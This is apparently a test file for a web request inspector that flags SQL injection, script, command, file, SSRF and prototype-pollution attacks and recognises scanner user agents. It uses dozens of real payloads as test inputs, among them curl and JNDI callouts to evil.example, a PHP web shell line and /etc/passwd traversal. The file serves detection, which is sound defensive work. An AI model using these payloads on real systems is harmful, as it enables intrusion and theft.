import assert from "node:assert/strict";
import { test } from "node:test";
import { attackIn, attackInAddress, attackInBody, clientAddress, isHackingTool, readText, visitorKind } from "../src/inspect.ts";

const from = (ip: string) => clientAddress(new Headers({ "cf-connecting-ip": ip }));
const address = (rest: string) => attackInAddress(new URL(`https://example.com${rest}`));
const send = (type: string, body: string) =>
  new Request("https://example.com/form", { method: "POST", headers: { "content-type": type }, body });

test("an IPv4 visitor is known by their address", () => {
  assert.equal(from("203.0.113.9"), "203.0.113.9");
  assert.equal(from("::ffff:203.0.113.9"), "203.0.113.9");
});

test("an IPv6 visitor is known by their network, so changing the last half doesn't help", () => {
  assert.equal(from("2001:db8:1:2:aaaa:bbbb:cccc:dddd"), "2001:db8:1:2::/64");
  assert.equal(from("2001:DB8:0001:0002::1"), "2001:db8:1:2::/64");
  assert.equal(from("2001:db8::1"), "2001:db8:0:0::/64");
});

test("a request with no address is still handled", () => {
  assert.equal(clientAddress(new Headers()), "unknown");
});

const ATTACKS: [string, string][] = [
  ["database attack", "' or 1=1"],
  ["database attack", "' OR '1'='1"],
  ["database attack", `" or "a"="a`],
  ["database attack", "x') or ('1'='1"],
  ["database attack", "admin'--"],
  ["database attack", "admin' -- -"],
  ["database attack", "admin' #"],
  ["database attack", "' or username = 'admin"],
  ["database attack", "' or name like '%a"],
  ["database attack", "'/**/or/**/1=1"],
  ["database attack", "' or ''='"],
  ["database attack", "' || 1=1"],
  ["database attack", "' or not 1=2"],
  ["database attack", "') or 5 like (5"],
  ["database attack", "1 or 1=1"],
  ["database attack", "1 AND 5734=5734"],
  ["database attack", "-1) or (1=1"],
  ["database attack", "1 union select null, null"],
  ["database attack", "1 UNION ALL SELECT username, password FROM users"],
  ["database attack", "1; drop table users"],
  ["database attack", "1' and sleep(5)"],
  ["database attack", "1); select pg_sleep(10)"],
  ["database attack", "x from information_schema.tables"],
  ["script attack", "<script>alert(1)</script>"],
  ["script attack", "<script >fetch('//evil.example')</script>"],
  ["script attack", "<img src=x onerror=alert(1)>"],
  ["script attack", `<svg/onload="confirm(1)">`],
  ["script attack", "javascript:alert(1)"],
  ["script attack", "javascript:document.location='https://evil.example'"],
  ["command attack", "x; cat /etc/hostname"],
  ["command attack", "x | bash"],
  ["command attack", "x && curl http://evil.example/a.sh"],
  ["command attack", "x; whoami"],
  ["command attack", "$(curl evil.example)"],
  ["command attack", "`id`"],
  ["command attack", "${jndi:ldap://evil.example/a}"],
  ["command attack", "${${lower:j}ndi:ldap://evil.example}"],
  ["command attack", "<?php system($_GET['c']); ?>"],
  ["command attack", "{{7*7}}"],
  ["file attack", "../../../etc/passwd"],
  ["file attack", "..\\..\\windows\\win.ini"],
  ["file attack", "/etc/shadow"],
  ["file attack", "php://filter/convert.base64-encode/resource=index"],
  ["server attack", "http://169.254.169.254/latest/meta-data/"],
  ["object attack", "__proto__[admin]"],
];

test("attacks are recognised and named", () => {
  for (const [name, text] of ATTACKS) assert.equal(attackIn(text), name, text);
});

test("hiding an attack behind encoding doesn't help", () => {
  assert.equal(attackIn("%27%20or%201%3D1"), "database attack");
  assert.equal(attackIn("%2527%2520or%25201%253D1"), "database attack");
  assert.equal(attackIn("%zz %27%20or%201%3D1"), "database attack", "one broken code must not switch the search off");
  assert.equal(attackIn("%2e%2e%2f%2e%2e%2fetc%2fpasswd"), "file attack");
});

// Every one of these is something a real person could type into a form or a search box.
const ORDINARY = [
  "JavaScript: The Good Parts",
  "JavaScript: Functions (part 2)",
  "mens' and womens' shoes like these",
  "boys' and girls' coats",
  "the parents' -- and the teachers' -- meeting",
  "O'Brien, O'Neil and Sons = partners",
  `He said "yes" and price = 5`,
  "rock 'n' roll and blues",
  "Credit Union Select Checking",
  "Western Union select branches",
  "I have two dogs; cat and mouse too",
  "please drop table 4 from my booking; update the time to 7",
  "I sleep (8 hours) a night, sleep(ish)",
  "5 > 3 and 2 < 4",
  "see ../readme for more",
  "C:\\Users\\me\\Pictures",
  "$(document).ready(function () {})",
  "const x = `${env.NAME} and ${user.name}`",
  "<b>Hello</b> <3 <- arrow",
  `<script async src="https://platform.example/widgets.js"></script>`,
  `<a href="https://example.org" onclick="track()">link</a>`,
  "What's the #1 burger? It's #2",
  "Tom & Jerry | Season 1",
  "{{ first_name }}, thanks!",
  "100% cotton, 50%off",
  "it's 5 o'clock; id like a table",
];

test("ordinary writing is never mistaken for an attack", () => {
  for (const text of ORDINARY) assert.equal(attackIn(text), null, text);
});

test("the address is searched value by value", () => {
  assert.equal(address("/item?id=1'+or+1=1"), "database attack");
  assert.equal(address("/item?id=1%27%20or%201=1&x=2"), "database attack");
  assert.equal(address("/item?file=..%2f..%2fetc%2fpasswd"), "file attack");
  assert.equal(address("/item?x[__proto__][admin]=1"), "object attack");
  assert.equal(address("/static/..%2f..%2f..%2fetc/passwd"), "file attack");
  assert.equal(address("/search?q=rock+%26+roll&page=2"), null);
  assert.equal(address("/about-us/2024/06/?utm_source=mail&utm_campaign=it's-here"), null);
});

test("an address never needs script code, so any of it counts there", () => {
  assert.equal(address("/?q=<script src=//evil.example/x.js>"), "script attack");
  assert.equal(address("/?q=<a onmouseover=x>"), "script attack");
});

test("small forms and JSON are searched, and can still be read afterwards", async () => {
  const form = send("application/x-www-form-urlencoded", "user=admin'--&pass=x");
  assert.equal(await attackInBody(form), "database attack");
  assert.equal(await form.text(), "user=admin'--&pass=x");

  assert.equal(await attackInBody(send("application/json", `{"a":[{"b":"\\u0027 or 1=1"}]}`)), "database attack");
  assert.equal(await attackInBody(send("application/json", `{"__proto__":{"admin":true}}`)), "object attack");
  assert.equal(await attackInBody(send("application/graphql+json", `{"query":"{ a }"}`)), null);
  assert.equal(await attackInBody(send("application/json", `{"note":"dogs; cat and mouse"}`)), null);
});

test("uploads, long texts and broken data are left alone", async () => {
  assert.equal(await attackInBody(send("text/plain", "' or 1=1")), null);
  assert.equal(await attackInBody(send("multipart/form-data; boundary=x", "' or 1=1")), null);
  assert.equal(await attackInBody(send("application/json", JSON.stringify("x".repeat(9000) + "' or 1=1"))), null);
  assert.equal(await attackInBody(send("application/json", "{broken")), null);
  assert.equal(await attackInBody(new Request("https://example.com/", { method: "DELETE" })), null);
});

test("hacking tools give themselves away by name, look-alikes don't", () => {
  for (const agent of ["sqlmap/1.8#stable (https://sqlmap.org)", "Mozilla/5.0 (compatible; Nmap Scripting Engine)", "Nuclei - Open-source"]) {
    assert.equal(isHackingTool(agent), true, agent);
  }
  for (const agent of ["python-httpx/0.27", "curl/8.7", "Mozilla/5.0 (Windows NT 10.0) Chrome/140", "Burpee-Seeds-App/2"]) {
    assert.equal(isHackingTool(agent), false, agent);
  }
});

test("visitors are described in plain words", () => {
  assert.equal(visitorKind("Mozilla/5.0 (Windows NT 10.0)", true), "AI agent");
  assert.equal(visitorKind("sqlmap/1.8", false), "Hacking tool");
  assert.equal(visitorKind("Mozilla/5.0 (Windows NT 10.0)", false), "Browser");
  assert.equal(visitorKind("Mozilla/5.0 (compatible; SomeBot/1.0)", false), "Script");
  assert.equal(visitorKind("curl/8.7", false), "Script");
});

test("reading stops as soon as there is too much", async () => {
  assert.equal(await readText(send("text/plain", "hello"), 5), "hello");
  assert.equal(await readText(send("text/plain", "hello!"), 5), null);
  assert.equal(await readText(new Request("https://example.com/"), 5), "");
});
